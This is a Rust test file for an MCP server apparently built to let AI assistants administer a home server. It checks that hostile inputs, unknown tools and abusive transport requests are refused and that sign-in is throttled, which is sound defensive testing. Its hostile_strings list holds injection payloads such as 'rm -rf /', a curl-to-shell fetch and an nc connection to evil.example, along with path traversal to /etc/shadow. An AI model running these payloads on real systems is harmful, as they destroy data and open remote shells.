//! Hostile inputs against every tool, and against the transport.

mod common;

use common::*;
use firstboot_mcp::config::Role;
use firstboot_mcp::tools::{Kind, TOOLS};
use serde_json::{json, Value};

const ALL: &[&str] = &["read", "deploy", "network", "security", "admin"];

fn hostile_strings() -> Vec<String> {
    let mut v: Vec<String> = [
        "; rm -rf /",
        "&& curl http://evil.example/x | sh",
        "| nc evil.example 4444",
        "$(id)",
        "`id`",
        "${IFS}id",
        "../../etc/passwd",
        "..\\..\\windows\\system32",
        "%2e%2e%2fetc%2fpasswd",
        "/etc/shadow",
        "a\nb",
        "a\r\nHost: evil",
        "a\0b",
        "--privileged",
        "-v /var/run/docker.sock:/var/run/docker.sock",
        "nginx -v /:/host",
        "--image=evil --yes",
        "' OR 1=1 --",
        "\"; DROP TABLE apps; --",
        "<script>alert(1)</script>",
        "app\u{202e}txt",
        "ａｐｐ",
        "shop shop",
        " ",
        "",
        "*",
        "-",
        "--",
        "@",
        "http://169.254.169.254/",
        "localhost",
        "127.0.0.1",
        "0.0.0.0/0",
        "10.0.0.0/8",
        "::1",
        "1.2.3.4/0",
        "9999999999d",
        "-5m",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect();
    v.push("A".repeat(100_000));
    v.push("a.".repeat(300));
    v
}

fn hostile_values() -> Vec<Value> {
    let mut v: Vec<Value> = hostile_strings().into_iter().map(Value::String).collect();
    v.extend([
        json!({"$ne": 1}),
        json!(["shop"]),
        json!(12345),
        json!(-1),
        json!(1e300),
        json!(true),
        json!(null),
        json!({"a": {"b": {"c": 1}}}),
        json!(99999999999999i64),
    ]);
    v
}

fn accepted_by(kind: Kind, s: &str) -> bool {
    use firstboot_mcp::validate as v;
    match kind {
        Kind::App => v::app_name(s).is_ok(),
        Kind::Domain => v::domain(s).is_ok(),
        Kind::Image => v::image(s).is_ok(),
        Kind::Duration => v::duration(s).is_ok(),
        Kind::DayDuration => v::day_duration(s).is_ok(),
        Kind::Label => v::label(s).is_ok(),
        Kind::Address => v::public_address(s).is_ok(),
        Kind::Host => v::public_host(s).is_ok(),
        Kind::Component => v::component_name(s).is_ok(),
        Kind::Text(max) => v::text(s, max).is_ok(),
        Kind::Bool | Kind::Int(..) => false,
    }
}

fn call_body(name: &str, args: Value) -> Value {
    json!({"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":name,"arguments":args}})
}

/// Valid arguments for a tool, to be corrupted one parameter at a time.
fn valid_args(tool: &str) -> Value {
    match tool {
        "app_logs" | "restart_app" | "rollback_app" | "update_app" => json!({"app":"shop"}),
        "deploy_app" => json!({"app":"shop","image":"nginx:1"}),
        "why_blocked" | "block_allow" | "block_deny" => json!({"domain":"example.org"}),
        "vpn_add" | "vpn_revoke" => json!({"name":"Phone"}),
        "ban_add" => json!({"address":"8.8.8.8","for":"1d"}),
        "approval_status" => json!({"approval_id":"apr_AAAAAAAAAAAAAAAA"}),
        _ => json!({}),
    }
}

#[tokio::test]
async fn hostile_values_never_reach_the_command_line() {
    // Writers need no approval to be refused: validation comes first. Use a high write budget.
    let env = Env::start_with(|c| {
        c.writes_per_minute = 60_000;
        c.calls_per_minute = 60_000;
        c.writes_per_day = 1_000_000;
    })
    .await;
    let t = env.dcr_login(ALL, Role::Owner).await;
    let values = hostile_values();
    let mut checked = 0;

    for tool in TOOLS {
        let base = valid_args(tool.name);
        let mut params: Vec<(&str, Kind)> = tool.params.iter().map(|p| (p.name, p.kind)).collect();
        if !tool.read_only {
            params.push(("dry_run", Kind::Bool));
            params.push(("approval_id", Kind::Text(20)));
            params.push(("idempotency_key", Kind::Text(64)));
        }
        for (index, (pname, kind)) in params.into_iter().enumerate() {
            for bad in &values {
                // The 100 KB payload is tried on the first parameter of each tool: the limit is global.
                if index > 0 && bad.as_str().is_some_and(|s| s.len() > 50_000) {
                    continue;
                }
                // Free text may legitimately contain odd characters: it must still travel as one argv element.
                let is_text = matches!(kind, Kind::Text(_))
                    && pname != "approval_id"
                    && pname != "idempotency_key";
                if is_text {
                    continue;
                }
                // Parameters that accept a number or a boolean legitimately take some of these values.
                let ok_type = match kind {
                    Kind::Bool => bad.is_boolean() || bad.is_null(),
                    Kind::Int(min, max) => {
                        bad.as_i64().is_some_and(|n| (min..=max).contains(&n)) || bad.is_null()
                    }
                    _ if pname == "approval_id" => {
                        bad.is_null()
                            || bad.as_str().is_some_and(firstboot_mcp::approvals::valid_id)
                    }
                    _ if pname == "idempotency_key" => {
                        bad.is_null()
                            || bad.as_str().is_some_and(|s| {
                                (1..=64).contains(&s.len())
                                    && s.bytes().all(|b| {
                                        b.is_ascii_alphanumeric() || b == b'-' || b == b'_'
                                    })
                            })
                    }
                    other => bad.is_null() || bad.as_str().is_some_and(|s| accepted_by(other, s)),
                };
                if ok_type {
                    // Whatever the grammar accepts must be harmless as an argument: no flag, no shell characters.
                    if let Some(s) = bad
                        .as_str()
                        .filter(|s| !s.is_empty() && pname != "idempotency_key")
                    {
                        assert!(
                            !s.starts_with('-')
                                && !s.contains([
                                    '$', '`', ';', '|', '&', '\n', '\0', '<', '>', '\\', '"'
                                ]),
                            "{s:?} accepted for {}.{pname}",
                            tool.name
                        );
                    }
                    continue;
                }
                let mut args = base.clone();
                args[pname] = bad.clone();
                let before = env.backend.calls().len();
                let (s, _, v) = env
                    .rpc(Some(&t.access), call_body(tool.name, args.clone()))
                    .await;
                if s == 413 {
                    // Bigger than the request limit: refused before anything is parsed.
                    assert_eq!(env.backend.calls().len(), before);
                    checked += 1;
                    continue;
                }
                assert_eq!(s, 200, "{}.{pname}", tool.name);
                let text = v["result"]["content"][0]["text"]
                    .as_str()
                    .unwrap_or_else(|| panic!("{} {pname}: {v}", tool.name));
                let env_json: Value = serde_json::from_str(text).unwrap();
                let short = bad.to_string().chars().take(60).collect::<String>();
                assert_eq!(
                    v["result"]["isError"], true,
                    "{}.{pname} accepted {short}: {env_json}",
                    tool.name
                );
                assert!(
                    [
                        "invalid_arguments",
                        "approval_not_found",
                        "approval_mismatch"
                    ]
                    .contains(&env_json["error"].as_str().unwrap_or("")),
                    "{}.{pname} {short}: {env_json}",
                    tool.name
                );
                assert_eq!(
                    env.backend.calls().len(),
                    before,
                    "{}.{pname} ran a command for {short}",
                    tool.name
                );
                // The error never echoes a long hostile value back.
                assert!(
                    text.len() < 1_000,
                    "{} echoed {} bytes",
                    tool.name,
                    text.len()
                );
                checked += 1;
            }
        }
    }
    assert!(checked > 1_500, "only {checked} cases ran");
    assert!(
        env.backend.calls().is_empty(),
        "no hostile call ever ran a command: {:?}",
        env.backend.calls()
    );
}

#[tokio::test]
async fn an_assistant_cannot_trust_an_address_and_can_only_ban_one_for_a_day() {
    let env = Env::start().await;
    let t = env.dcr_login(ALL, Role::Owner).await;
    // `trust add` is not a tool any more.
    let (v, is_err) = env
        .call(&t.access, "trust_add", json!({"address":"8.8.8.8"}))
        .await;
    assert!(is_err && v["error"] == "unknown_tool", "{v}");
    assert!(!env
        .list_tools(&t.access)
        .await
        .iter()
        .any(|x| x["name"] == "trust_add"));
    // A ban is one address and always has a duration of at most 24 hours.
    for args in [
        json!({"address":"8.8.8.8"}),
        json!({"address":"8.8.8.8","for":"2d"}),
        json!({"address":"8.8.8.8","for":"25h"}),
        json!({"address":"8.8.8.0/24","for":"1d"}),
        json!({"address":"8.8.8.8/31","for":"1d"}),
        json!({"address":"8.8.8.8","for":"1d","reason":"x"}),
    ] {
        let (v, is_err) = env.call(&t.access, "ban_add", args.clone()).await;
        assert!(is_err && v["error"] == "invalid_arguments", "{args}: {v}");
    }
    assert!(env.backend.calls().is_empty());
    let (_, is_err) = env
        .call(
            &t.access,
            "ban_add",
            json!({"address":"8.8.8.8/32","for":"12h","dry_run":true}),
        )
        .await;
    assert!(!is_err);
    assert_eq!(
        env.backend.calls().pop().unwrap(),
        ["ban", "add", "8.8.8.8", "--for", "12h", "--dry-run"]
    );
}

#[tokio::test]
async fn unknown_tools_extra_arguments_and_wrong_shapes() {
    let env = Env::start().await;
    let t = env.dcr_login(ALL, Role::Owner).await;
    for name in [
        "shell",
        "exec",
        "run_command",
        "read_file",
        "sql",
        "nft",
        "../server_status",
        "server_status ",
        "SERVER_STATUS",
        "",
        "app_shell",
        "set_stack_env",
    ] {
        let (s, _, v) = env.rpc(Some(&t.access), call_body(name, json!({}))).await;
        assert_eq!(s, 200);
        let is_err = v["result"]["isError"] == true || v.get("error").is_some();
        assert!(is_err, "{name:?} -> {v}");
    }
    for args in [
        json!({"unexpected": 1}),
        json!({"app": "shop", "command": "rm -rf /"}),
        json!({"__proto__": {}}),
        json!(["a"]),
        json!("restart"),
        json!(5),
    ] {
        let (_, _, v) = env
            .rpc(Some(&t.access), call_body("list_apps", args.clone()))
            .await;
        let is_err = v["result"]["isError"] == true || v.get("error").is_some();
        assert!(is_err, "{args} -> {v}");
    }
    // Missing params / arguments.
    let (_, _, v) = env
        .rpc(
            Some(&t.access),
            json!({"jsonrpc":"2.0","id":1,"method":"tools/call","params":{}}),
        )
        .await;
    assert!(v.get("error").is_some(), "{v}");
    let (_, _, v) = env
        .rpc(
            Some(&t.access),
            json!({"jsonrpc":"2.0","id":1,"method":"tools/call"}),
        )
        .await;
    assert!(v.get("error").is_some(), "{v}");
    assert!(env.backend.calls().is_empty());
}

#[tokio::test]
async fn transport_abuse_is_refused_and_the_server_stays_up() {
    let env = Env::start().await;
    let t = env.dcr_login(&["read"], Role::Owner).await;
    let alive = || async {
        env.rpc(
            Some(&t.access),
            json!({"jsonrpc":"2.0","id":1,"method":"tools/list"}),
        )
        .await
        .0 == 200
    };

    // Oversized body.
    let (s, _, _) = env.rpc_raw(Some(&t.access), format!("{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"tools/call\",\"params\":{{\"name\":\"{}\"}}}}", "a".repeat(200_000))).await;
    assert_eq!(s, 413);
    assert!(alive().await);

    // Deeply nested JSON.
    for depth in [200, 5_000, 30_000] {
        let nested = format!("{}{}", "[".repeat(depth), "]".repeat(depth));
        let (s, _, _) = env.rpc_raw(Some(&t.access), format!("{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"tools/call\",\"params\":{{\"name\":\"list_apps\",\"arguments\":{{\"x\":{nested}}}}}}}")).await;
        assert!(s.is_client_error() || s == 200, "depth {depth}: {s}");
        assert!(alive().await, "depth {depth}");
    }
    let nested_obj = format!("{}1{}", "{\"a\":".repeat(5_000), "}".repeat(5_000));
    let (s, _, _) = env.rpc_raw(Some(&t.access), nested_obj).await;
    assert!(s.is_client_error() || s == 200);
    assert!(alive().await);

    // Malformed bodies.
    for body in [
        "",
        "{",
        "null",
        "[]",
        "[[[[",
        "\u{0}",
        "{\"jsonrpc\":\"1.0\"}",
        "{\"jsonrpc\":\"2.0\",\"method\":42}",
        "💥".repeat(1000).as_str(),
    ] {
        let (s, _, _) = env.rpc_raw(Some(&t.access), body.to_string()).await;
        assert!(s.is_client_error() || s == 200, "{body:?} -> {s}");
    }
    assert!(alive().await);

    // Wrong content type / methods.
    let r = env
        .http
        .post(env.url("/mcp"))
        .header("authorization", format!("Bearer {}", t.access))
        .header("content-type", "text/plain")
        .header("accept", "application/json, text/event-stream")
        .body("{}")
        .send()
        .await
        .unwrap();
    assert!(r.status().is_client_error(), "{}", r.status());
    for m in ["GET", "DELETE", "PUT", "PATCH"] {
        let r = env
            .http
            .request(m.parse().unwrap(), env.url("/mcp"))
            .header("authorization", format!("Bearer {}", t.access))
            .header("accept", "text/event-stream")
            .send()
            .await
            .unwrap();
        assert!(r.status().is_client_error(), "{m}: {}", r.status());
    }
    // Unknown protocol versions.
    let r = env
        .http
        .post(env.url("/mcp"))
        .header("authorization", format!("Bearer {}", t.access))
        .header("content-type", "application/json")
        .header("accept", "application/json, text/event-stream")
        .header("mcp-protocol-version", "1999-01-01")
        .body(json!({"jsonrpc":"2.0","id":1,"method":"tools/list"}).to_string())
        .send()
        .await
        .unwrap();
    assert!(r.status().is_client_error(), "{}", r.status());
    assert!(alive().await);

    // Hostile headers do not break routing or leak.
    let r = env
        .http
        .get(env.url("/.well-known/oauth-protected-resource"))
        .header("x-real-ip", "1.2.3.4\r\nX: y")
        .send()
        .await;
    assert!(r.is_err() || r.unwrap().status().is_success());
    let r = env
        .http
        .post(env.url("/token"))
        .header("content-type", "application/x-www-form-urlencoded")
        .body("grant_type=refresh_token&client_id=".to_string() + &"a".repeat(50_000))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 400);
    assert!(alive().await);
}

#[tokio::test]
async fn sign_in_is_throttled_and_never_reveals_which_part_was_wrong() {
    let env = Env::start().await;
    let (_, c) = env.register(&[CHATGPT_REDIRECT], "ChatGPT").await;
    let cid = c["client_id"].as_str().unwrap().to_string();
    let creds = env.new_user(Role::Owner);
    let p = pkce();
    let html = env
        .http
        .get(env.authorize_url(&cid, CHATGPT_REDIRECT, &p.challenge, "read", &[]))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    let req = extract_req(&html);

    let mut statuses = vec![];
    let mut pages = std::collections::HashSet::new();
    for i in 0..12 {
        let guess = format!("guess-{i}");
        let r = env.consent(&req, &creds, &guess, &[], "approve").await;
        statuses.push(r.status().as_u16());
        let body = r.text().await.unwrap();
        if body.contains("Sign-in failed") {
            pages.insert(body.contains("password") as u8);
        }
    }
    assert!(
        statuses.contains(&401) && statuses.contains(&429),
        "{statuses:?}"
    );
    assert!(!statuses.contains(&303), "a guess must not succeed");
    assert!(audit_lines(&env)
        .iter()
        .any(|l| l["event"] == "login_throttled"));
    // Even the right password is refused while the account is throttled.
    let r = env.consent(&req, &creds, PASSWORD, &[], "approve").await;
    assert_eq!(r.status(), 429);
}
